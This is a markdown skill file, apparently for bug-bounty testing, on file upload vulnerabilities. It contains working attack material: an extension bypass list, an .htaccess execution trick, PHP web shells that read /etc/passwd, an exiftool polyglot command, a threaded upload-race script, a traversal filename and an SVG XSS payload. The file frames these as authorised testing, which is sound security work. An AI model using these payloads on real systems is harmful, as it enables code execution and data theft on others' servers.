---
name: bb-file-upload
description: "Upload handling: extension/MIME bypass, polyglots, upload-to-RCE chains."
---

# File Upload & Content Handling — Bug Bounty Skill

## Overview

A file upload becomes a vulnerability when **the layer that decides a file's type disagrees with the layer
that later serves or parses it**. The upload validator trusts the extension or the declared
`Content-Type`; the web server sniffs the bytes, or the storage path serves it inline, or a parser acts on
embedded content — and the two views diverge in the attacker's favour.

**The bug is a divergence, not a single check.** One layer alone rarely tells you anything; the finding is
where two layers hold different beliefs about the same file.

### The five things to resolve on any upload

1. **How the type is decided** — extension check, client-declared `Content-Type`, magic-byte sniff, or a
   combination.
2. **Whether the file is re-encoded** on the way in (an image recompressed through a hardened pipeline
   strips polyglots; a validated-then-stored-verbatim file does not).
3. **Where it is stored** — inside the web root or outside, under the original name or a randomized one.
4. **How it is served** — inline or as an attachment, from the application origin or a separate no-execute
   origin, with which `Content-Type`.
5. **What parses it** — any converter, thumbnailer, renderer or AV step that acts on the content.

**The strongest false-positive killers live in the serve layer.** A no-execute sandboxed origin with a
forced download disposition and a fixed inert content type neutralises the file *regardless of its bytes*.
Resolve the serve behaviour before you invest in payloads.

## Techniques & Methodology

### 1. Establish the type decision and the serve behaviour first

Read the validator (what does it accept?) and the serve path (what happens to the file afterwards?). The
divergence between them is the bug.

### 2. Work the extension and type-check bypasses

The classic ladder, in order of how often it lands:

```
shell.php                     # no check at all
shell.php.jpg                 # double extension: validator reads the last, server reads the first
shell.jpg.php                 # reverse double extension
shell.php%00.jpg              # null byte (old runtimes truncate)
shell.php.                    # trailing dot (Windows strips it)
shell.php%20                  # trailing space
shell.pHp                     # case variation
shell.phtml / .php5 / .php7 / .phar / .shtml   # alternate executable extensions
```

If the validator is an extension denylist, **upload `.htaccess` first** to make an otherwise-inert
extension executable:

```
AddType application/x-httpd-php .l33t
```

then upload `shell.l33t`.

If the validator trusts the declared `Content-Type`, change it in the request:

```
Content-Type: image/jpeg        # while the body is PHP
```

### 3. Bypass via the content check itself

Where a magic-byte or image check exists, satisfy it and keep the payload:

```bash
# a real JPEG with the payload appended -> passes an image check, still executes
exiftool -Comment="<?php echo 'START ' . file_get_contents('/etc/passwd') . ' END'; ?>" \
  photo.jpg -o polyglot.php
```

A polyglot passes one content check yet executes in another context — the defining shape of this class.

Also test:

- **Appended data** — a valid GIF/JPEG header followed by script.
- **SVG as the payload** — an SVG is XML and executes script when served inline from the app origin (see
  [xss.md](xss.md) and [xxe.md](xxe.md) for the two sinks it opens).
- **The filename field** for traversal (see below).

### 4. Traverse out of the intended directory

The filename in the multipart part is attacker-controlled:

```http
Content-Disposition: form-data; name="avatar"; filename="..%2fshell.php"
```

Uploading into a parent directory where execution is enabled completes the chain. Test the encoded
(`%2f`), double-encoded, and backslash forms, and check whether the stored path is normalized before use.

### 5. Win the validate-then-delete race

Where the server writes the file, validates it, and **deletes it if invalid**, there is a window between
write and delete in which the file exists at its final path:

```python
import threading, requests

def upload():
    requests.post(URL, files={'avatar': ('shell.php',
        '<?php echo file_get_contents("/etc/passwd"); ?>')})

def read():
    r = requests.get(FILE_URL)
    print(r.text)

for _ in range(100):
    threading.Thread(target=upload).start()
    threading.Thread(target=read).start()
```

The race window is the vulnerability; see [race_condition.md](race_condition.md) for the timing techniques
that make it reliable.

### 6. Attack the parser, not just the serve path

An uploaded image or document fed to a converter can be exploited through its *embedded* content rather
than its execution: an ImageMagick-style delegate command, an external reference resolved during
conversion, an embedded script, or an XXE in an office document's XML part. Hardening the parser
(delegates and external entities disabled) closes it — check whether that hardening is present.

### 7. Find where the file is served, and how

The decisive test is what happens when you fetch the stored file:

- Served **inline** from the application origin with a sniffable `Content-Type` → the active-content path
  (stored XSS, or parser execution).
- Served as an **attachment** from a **separate no-execute origin** with a fixed inert type → closed.
- Served from the app origin but with `Content-Disposition: attachment` and a hard content type →
  largely closed, unless the browser sniffs.

Check the `Content-Type` actually returned, not the one the validator accepted.

## Payload / Script Library

Minimal web shell for confirming the execution path (authorised testing only):

```php
<?php echo file_get_contents('/etc/passwd'); ?>
```

Extension bypass ladder:

```
shell.php
shell.php.jpg
shell.jpg.php
shell.php%00.jpg
shell.php.
shell.php%20
shell.pHp
shell.phtml
shell.php5
shell.phar
shell.shtml
```

`.htaccess` to make an inert extension executable:

```
AddType application/x-httpd-php .l33t
```

Content-Type spoofing on the multipart part:

```http
Content-Type: image/jpeg
```

Polyglot generation (valid image, executable payload appended):

```bash
exiftool -Comment="<?php echo 'START ' . file_get_contents('/etc/passwd') . ' END'; ?>" \
  photo.jpg -o polyglot.php
```

Path traversal in the filename:

```http
Content-Disposition: form-data; name="avatar"; filename="..%2fshell.php"
```

Race the validate-then-delete window:

```python
import threading, requests

def upload():
    requests.post(URL, files={'avatar': ('shell.php',
        '<?php echo file_get_contents("/etc/passwd"); ?>')})

def read():
    print(requests.get(FILE_URL).text)

for _ in range(100):
    threading.Thread(target=upload).start()
    threading.Thread(target=read).start()
```

SVG as active content (stored XSS when served inline from the app origin):

```xml
<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>
```

## Tools

- **Burp Suite** — intercept the multipart request and edit the `filename`, the part `Content-Type`, and
  the body independently. This is the primary tool; the divergence is visible only here.
- **`exiftool`** — build polyglot files that pass a content check and still execute.
- **`requests` / a threading script** — win the validate-then-delete race.
- **`ffuf` / `dirsearch`** — find the upload directory and any sibling path that serves it, plus the
  extensions the server actually executes.
- **A webshell-less proof** — an out-of-band fetch or a file read into the response is usually enough to
  prove execution without leaving a shell behind.
- **The response headers of the served file** — `Content-Type`, `Content-Disposition`, and the origin tell
  you whether the serve layer is a control or a gap.

## Testing Checklist

- [ ] Find every upload feature (avatar, document, import, export, attachment, resume).
- [ ] Determine how the type is decided (extension, declared type, magic bytes, combination).
- [ ] Test whether the file is re-encoded on the way in.
- [ ] Determine where it is stored (web root or not, original or randomized name).
- [ ] Work the extension bypass ladder, one variant at a time.
- [ ] Try an `.htaccess` upload to enable an inert extension.
- [ ] Spoof the part `Content-Type` while keeping the payload.
- [ ] Build a polyglot and test whether it passes the content check and still executes.
- [ ] Test traversal in the `filename` field.
- [ ] Test the validate-then-delete race where applicable.
- [ ] Test the parser path (converter, thumbnailer, document reader) for embedded-content exploitation.
- [ ] Fetch the stored file and read its actual `Content-Type`, `Content-Disposition` and origin.
- [ ] Upload an SVG and check whether it is served inline from the app origin.
- [ ] Confirm with the minimum proof, and remove anything you uploaded.

## Notes & Edge Cases

- **The bug is the divergence, not a single check.** An extension check that agrees with the serve layer is
  not a finding; an extension check the serve layer contradicts is.
- **The serve layer is the strongest killer.** A no-execute sandboxed origin with a forced download and a
  fixed inert content type neutralises the file whatever its bytes — resolve it first, or you will report
  uploads that cannot execute.
- **Re-encoding strips payloads.** An image recompressed through a hardened pipeline destroys polyglot and
  parser content. Check whether the pipeline re-encodes before claiming a polyglot works.
- **"It's only an image" is not a defence.** An SVG, or a polyglot served inline from the app origin, is
  active content.
- **"We check the extension" invites the follow-up question** — does the serve layer agree? A double
  extension or a sniffed type diverges from the extension.
- **The stored filename matters as much as the validator.** A randomized name outside the web root closes
  the direct-request path even when the validator is weak.
- **Attack the parser, not just the server.** A converter that acts on embedded delegates or external
  references is code execution or SSRF, and hardening the parser is a separate control from the serve path.
- **The archive case routes elsewhere.** An uploaded zip is this class only as far as accepting and storing
  it; the expansion write primitive (zip-slip, resource exhaustion) is its own concern.
- **Clean up after yourself.** Do not leave uploaded files behind, and never leave a working webshell on a
  production host — use the minimum proof and remove it.
